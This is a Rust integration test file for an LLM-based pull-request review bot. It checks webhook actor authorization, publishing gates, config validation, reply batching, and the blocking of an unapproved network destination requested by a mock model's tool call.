    let record = WorkflowPublisher::evaluate_and_publish(&sandbox, None, &params)
        .await
        .unwrap();

    assert_eq!(record.action_taken, "dry_run_simulated");
    assert!(record.success);
    assert_eq!(record.published_sha, None);
}

#[tokio::test]
async fn test_fix_publisher_requires_authenticated_client_even_with_changes() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    sandbox.write_file("edited.txt", "changed").await.unwrap();
    let params = WorkflowParams {
        repo_full_name: "owner/repo".into(),
        pr_number: 19,
        base_branch: "main".into(),
        pr_branch: "fix".into(),
        comment_id: None,
        installation_id: Some(101),
        mode: WorkflowMode::Fix,
        actor: "alice".into(),
        dry_run: false,
        head_sha: Some("starting-commit".into()),
        from_webhook: true,
        messages: vec![],
    };
    let err = WorkflowPublisher::evaluate_and_publish(&sandbox, None, &params)
        .await
        .unwrap_err();
    assert!(matches!(err, openreview::error::AppError::Unauthorized(_)));
    assert_eq!(sandbox.read_file("edited.txt").await.unwrap(), "changed");
}

#[tokio::test]
async fn test_progressive_skill_discovery() {
    let temp = tempfile::tempdir().unwrap();
    let root = temp.path();

    let skill_dir = root.join(".agents").join("skills").join("next-practices");
    tokio::fs::create_dir_all(&skill_dir).await.unwrap();
    let skill_md = r#"---
name: next-practices
description: Best practices for Next.js 16
---

# Next.js 16 Best Practices
- Use Server Components
"#;
    tokio::fs::write(skill_dir.join("SKILL.md"), skill_md)
        .await
        .unwrap();

    let search_paths = [root.join(".agents").join("skills")];
    let search_refs: Vec<&std::path::Path> = search_paths.iter().map(|p| p.as_path()).collect();
    let discovered = discover_skills(&search_refs).await;

    assert_eq!(discovered.len(), 1);
    assert_eq!(discovered[0].name, "next-practices");
    assert!(discovered[0].content.contains("Use Server Components"));
}

#[tokio::test]
async fn test_pr_context_formatting() {
    let ctx = PullRequestContext {
        repo_full_name: "owner/repo".to_string(),
        pr_number: 101,
        title: "Security patch".to_string(),
        description: "Closes CVE-1234".to_string(),
        base_branch: "main".to_string(),
        base_sha: "abc1234".to_string(),
        head_branch: "patch-1".to_string(),
        head_sha: "def5678".to_string(),
        is_fork: true,
        diff: "diff --git a/src/lib.rs b/src/lib.rs\n+ safe_code();".to_string(),
        changed_files: vec![openreview::github::types::ChangedFile {
            filename: "src/lib.rs".to_string(),
            previous_filename: None,
            status: "modified".to_string(),
            additions: 1,
            deletions: 0,
            changes: 1,
            patch: Some("+ safe_code();".to_string()),
        }],
    };

    let prompt = ctx.to_prompt_context();
    assert!(prompt.contains("Pull Request Context: #101: Security patch"));
    assert!(prompt.contains("This PR originates from an external fork"));
    assert!(prompt.contains("src/lib.rs"));
    assert!(prompt.contains("safe_code()"));
}

#[tokio::test]
async fn test_multi_installation_token_isolation() {
    let token_mgr = TokenManager::new();
    // Initially, invalidating a nonexistent token does not crash
    token_mgr.invalidate(1001).await;
    token_mgr.invalidate(2002).await;
}

#[test]
fn test_bot_command_matrix() {
    let fix_cmd = parse_bot_command("@openreview fix please format code", "openreview").unwrap();
    assert_eq!(fix_cmd.mode, WorkflowMode::Fix);
    assert_eq!(fix_cmd.prompt, "please format code");

    let review_cmd =
        parse_bot_command("@openreview review check performance", "openreview").unwrap();
    assert_eq!(review_cmd.mode, WorkflowMode::Review);
    assert_eq!(review_cmd.prompt, "check performance");

    let suggest_cmd = parse_bot_command("@openreview suggest refactoring", "openreview").unwrap();
    assert_eq!(suggest_cmd.mode, WorkflowMode::Review);
    assert_eq!(suggest_cmd.prompt, "refactoring");

    let unqualified = parse_bot_command("@openreview any concerns?", "openreview").unwrap();
    assert_eq!(unqualified.mode, WorkflowMode::Review);
}

#[test]
fn test_verification_report_markdown_generation() {
    let report = VerificationReport {
        outcome: openreview::workflow::verification::VerificationOutcome::Failed,
        all_passed: false,
        checks: vec![VerificationCheck {
            name: "Linter".to_string(),
            command: "cargo clippy".to_string(),
            passed: false,
            exit_code: 1,
            output_snippet: "error: aborting due to 1 previous error".to_string(),
        }],
        skipped_reason: None,
    };

    let md = report.to_markdown();
    assert!(md.contains("❌ **Linter**"));
    assert!(md.contains("Automatic publishing blocked"));
}

#[tokio::test]
async fn review_e2e_probe_rejects_unapproved_destination_before_network_access() {
    use openreview::llm::types::MessageRole;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    struct ProbeLlm {
        url: String,
        calls: AtomicUsize,
        observed: Arc<std::sync::Mutex<String>>,
    }

    #[async_trait::async_trait]
    impl LlmProvider for ProbeLlm {
        async fn complete(
            &self,
            _system: &str,
            messages: &[ChatMessage],
            _tools: &[ToolDefinition],
        ) -> openreview::error::Result<LlmResponse> {
            let call = self.calls.fetch_add(1, Ordering::SeqCst);
            if call == 0 {
                return Ok(LlmResponse {
                    content: None,
                    tool_calls: vec![ToolCall {
                        id: "e2e-security-probe".into(),
                        name: "e2eFindErrors".into(),
                        arguments: json!({"url": self.url}),
                        thought_signature: None,
                    }],
                    input_tokens: 1,
                    output_tokens: 1,
                });
            }
            let result = messages
                .iter()
                .find(|message| message.role == MessageRole::Tool)
                .expect("tool response should reach the model");
            *self.observed.lock().unwrap() = result.content.clone();
            Ok(LlmResponse {
                content: Some("Review completed with no network probe".into()),
                tool_calls: vec![],
                input_tokens: 1,
                output_tokens: 1,
            })
        }

        fn model_name(&self) -> &str {
            "e2e-policy-regression"
        }
    }

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/", listener.local_addr().unwrap());
    let connected = Arc::new(AtomicBool::new(false));
    let connected_server = connected.clone();
    let server = tokio::spawn(async move {
        if let Ok(Ok((mut stream, _))) =
            tokio::time::timeout(std::time::Duration::from_secs(2), listener.accept()).await
        {
            connected_server.store(true, Ordering::SeqCst);
            let _ = stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK")
                .await;
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let observed = Arc::new(std::sync::Mutex::new(String::new()));
    let llm = ProbeLlm {
        url,
        calls: AtomicUsize::new(0),
        observed: observed.clone(),
    };
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    );
    let result = runner.run(vec![]).await.unwrap();
    server.abort();

    assert!(result.success);
    assert!(
        observed
            .lock()
            .unwrap()
            .contains("Security Error: E2E destination not authorized"),
        "the agent must receive an explicit authorization denial before any request"
    );
    assert!(
        !connected.load(Ordering::SeqCst),
        "the unapproved destination must never receive a connection"
    );
}

#[tokio::test]
async fn test_project_verifier_detects_clean_empty_dir() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".to_string(), String::new());
    let report = ProjectVerifier::run_verification(&sandbox).await.unwrap();
    // A repository with no detected checks must not be automatically published.
    assert!(!report.all_passed);
    assert_eq!(
        report.outcome,
        openreview::workflow::verification::VerificationOutcome::Unavailable
    );
    assert!(report.checks.is_empty());
}

#[tokio::test]
async fn signed_public_review_commands_are_rejected_before_job_creation() {
    let mut config = create_test_config();
    config.review_allowed_actors.clear();
    config.allow_public_reviews = false;
    let secret = config.github_app_webhook_secret.clone();
    let llm = Arc::new(MockLlm::new(vec![]));
    let coordinator = Arc::new(WorkflowCoordinator::new(
        config.clone(),
        llm.clone(),
        Arc::new(LocalSandboxDriver),
    ));
    let jobs = Arc::new(JobManager::default());
    let metrics = Arc::new(Metrics::new());
    let app = create_router(AppState {
        config,
        coordinator,
        metrics: metrics.clone(),
        jobs: jobs.clone(),
    });
    let payload = json!({
        "action": "created",
        "issue": {
            "id": 10, "number": 55, "title": "Example",
            "pull_request": {
                "url": "https://api.github.com/repos/test/repo/pulls/55",
                "html_url": "https://github.com/test/repo/pull/55"
            }
        },
        "comment": {
            "id": 200,
            "body": "@openreview review",
            "user": { "id": 10, "login": "untrusted-commenter" },
            "html_url": "https://github.com/test/repo/pull/55#issuecomment-200"
        },
        "repository": {
            "id": 100, "name": "repo", "full_name": "test/repo",
            "owner": { "id": 1, "login": "test" }
        },
        "installation": { "id": 8888 }
    });
    let bytes = serde_json::to_vec(&payload).unwrap();
    let signature = sign_payload(&secret, &bytes);
    for delivery in ["untrusted-a", "untrusted-b"] {
        let response = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/webhooks/github")
                    .header("x-github-event", "issue_comment")
                    .header("x-github-delivery", delivery)
                    .header("x-hub-signature-256", signature.clone())
                    .body(Body::from(bytes.clone()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::OK);
        let body = axum::body::to_bytes(response.into_body(), usize::MAX)
            .await
            .unwrap();
        let decoded: serde_json::Value = serde_json::from_slice(&body).unwrap();
        assert_eq!(decoded["reason"], "review_actor_not_approved");
    }
    let review_comment = json!({
        "action": "created",
        "pull_request": {
            "id": 10, "number": 55, "title": "Example", "body": null,
            "head": { "ref": "feature", "sha": "abc", "repo": null },
            "base": { "ref": "main", "sha": "def", "repo": null },
            "html_url": "https://github.com/test/repo/pull/55",
            "user": { "id": 2, "login": "author" }
        },
        "comment": {
            "id": 201, "body": "@openreview review",
            "user": { "id": 10, "login": "untrusted-commenter" }
        },
        "repository": payload["repository"],
        "installation": { "id": 8888 }
    });
    let review_bytes = serde_json::to_vec(&review_comment).unwrap();
    let review_response = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/webhooks/github")
                .header("x-github-event", "pull_request_review_comment")
                .header("x-github-delivery", "untrusted-review-comment")
                .header("x-hub-signature-256", sign_payload(&secret, &review_bytes))
                .body(Body::from(review_bytes))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(review_response.status(), StatusCode::OK);
    let body = axum::body::to_bytes(review_response.into_body(), usize::MAX)
        .await
        .unwrap();
    let decoded: serde_json::Value = serde_json::from_slice(&body).unwrap();
    assert_eq!(decoded["reason"], "review_actor_not_approved");

    assert_eq!(
        llm.calls.load(std::sync::atomic::Ordering::SeqCst),
        0,
        "rejected requests must not reach the provider"
    );
    assert!(
        jobs.list_jobs().await.is_empty(),
        "disallowed reviewers must not create payable jobs"
    );
    assert_eq!(
        metrics
            .reviews_rejected
            .load(std::sync::atomic::Ordering::Relaxed),
        3,
        "all rejected signed comments should be counted without exposing actor identity"
    );
}

#[test]
fn invalid_review_admission_configuration_fails_before_startup() {
    for (key, invalid) in [
        ("REVIEW_ACTOR_DAILY_LIMIT", "0"),
        ("REVIEW_REPO_DAILY_LIMIT", "not-a-number"),
        ("REVIEW_INSTALLATION_DAILY_LIMIT", "10001"),
        ("ALLOW_PUBLIC_REVIEWS", "maybe"),
    ] {
        let output = std::process::Command::new(env!("CARGO_BIN_EXE_openreview"))
            .arg("verify-config")
            .env(key, invalid)
            .output()
            .unwrap();
        assert!(
            !output.status.success(),
            "invalid {key}={invalid} must fail"
        );
        assert!(String::from_utf8_lossy(&output.stderr).contains(key));
    }
}

/// Recording GitHub test server for issue #51: counts POSTs to the PR
/// comments endpoint and answers with the queued status lines in order
/// (the last status repeats once the queue is exhausted).
async fn recording_github_server(
    statuses: Vec<&'static str>,
) -> (
    String,
    Arc<std::sync::atomic::AtomicUsize>,
    tokio::task::JoinHandle<()>,
) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let posts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let counted = posts.clone();
    let server = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            // Read one full HTTP request: headers, then Content-Length body bytes.
            let mut buf = Vec::new();
            let mut chunk = [0u8; 4096];
            let header_end = loop {
                if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n").map(|p| p + 4) {
                    break pos;
                }
                match stream.read(&mut chunk).await {
                    Ok(0) | Err(_) => break 0,
                    Ok(n) => buf.extend_from_slice(&chunk[..n]),
                }
            };
            if header_end == 0 {
                continue;
            }
            let headers = String::from_utf8_lossy(&buf[..header_end]).to_lowercase();
            let content_length: usize = headers
                .lines()
                .find_map(|line| line.strip_prefix("content-length:"))
                .and_then(|value| value.trim().parse().ok())
                .unwrap_or(0);
            while buf.len() < header_end + content_length {
                match stream.read(&mut chunk).await {
                    Ok(0) | Err(_) => break,
                    Ok(n) => buf.extend_from_slice(&chunk[..n]),
                }
            }
            let request = String::from_utf8_lossy(&buf).to_string();
            assert!(
                request.starts_with("POST /repos/owner/repo/issues/1/comments HTTP/1.1"),
                "unexpected request: {request}"
            );
            let index = counted.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            let status = statuses[index.min(statuses.len() - 1)];
            let body = "{}";
            let response = format!(
                "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            let _ = stream.write_all(response.as_bytes()).await;
        }
    });
    (format!("http://{addr}"), posts, server)
}

fn two_reply_response() -> LlmResponse {
    LlmResponse {
        content: None,
        tool_calls: vec![
            ToolCall {
                id: "call_reply_1".to_string(),
                name: "reply".to_string(),
                arguments: json!({"body": "First review report"}),
                thought_signature: None,
            },
            ToolCall {
                id: "call_reply_2".to_string(),
                name: "reply".to_string(),
                arguments: json!({"body": "Duplicate review report"}),
                thought_signature: None,
            },
        ],
        input_tokens: 100,
        output_tokens: 50,
    }
}

#[tokio::test]
async fn review_batch_stops_after_first_successful_reply() {
    let (base_url, posts, _server) = recording_github_server(vec!["201 Created"]).await;
    let github =
        openreview::github::client::GitHubClient::with_base_url("test-token".into(), base_url)
            .unwrap();
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let mock_llm = MockLlm::new(vec![two_reply_response()]);

    let runner = AgentRunner::new(
        &sandbox,
        Some(&github),
        &mock_llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        false,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    assert!(result.success);
    assert_eq!(result.replies_posted, 1);
    assert_eq!(
        posts.load(std::sync::atomic::Ordering::SeqCst),
        1,
        "a Review batch must post exactly one report, not one per reply call"
    );
}

#[tokio::test]
async fn review_batch_failed_first_reply_falls_through_to_second() {
    let (base_url, posts, _server) =
        recording_github_server(vec!["500 Internal Server Error", "201 Created"]).await;
    let github =
        openreview::github::client::GitHubClient::with_base_url("test-token".into(), base_url)
            .unwrap();
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let mock_llm = MockLlm::new(vec![two_reply_response()]);

    let runner = AgentRunner::new(
        &sandbox,
        Some(&github),
        &mock_llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        false,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    assert!(result.success);
    assert_eq!(result.replies_posted, 1);
    assert_eq!(
        posts.load(std::sync::atomic::Ordering::SeqCst),
        2,
        "a failed first reply must not block the second reply in the batch"
    );
}
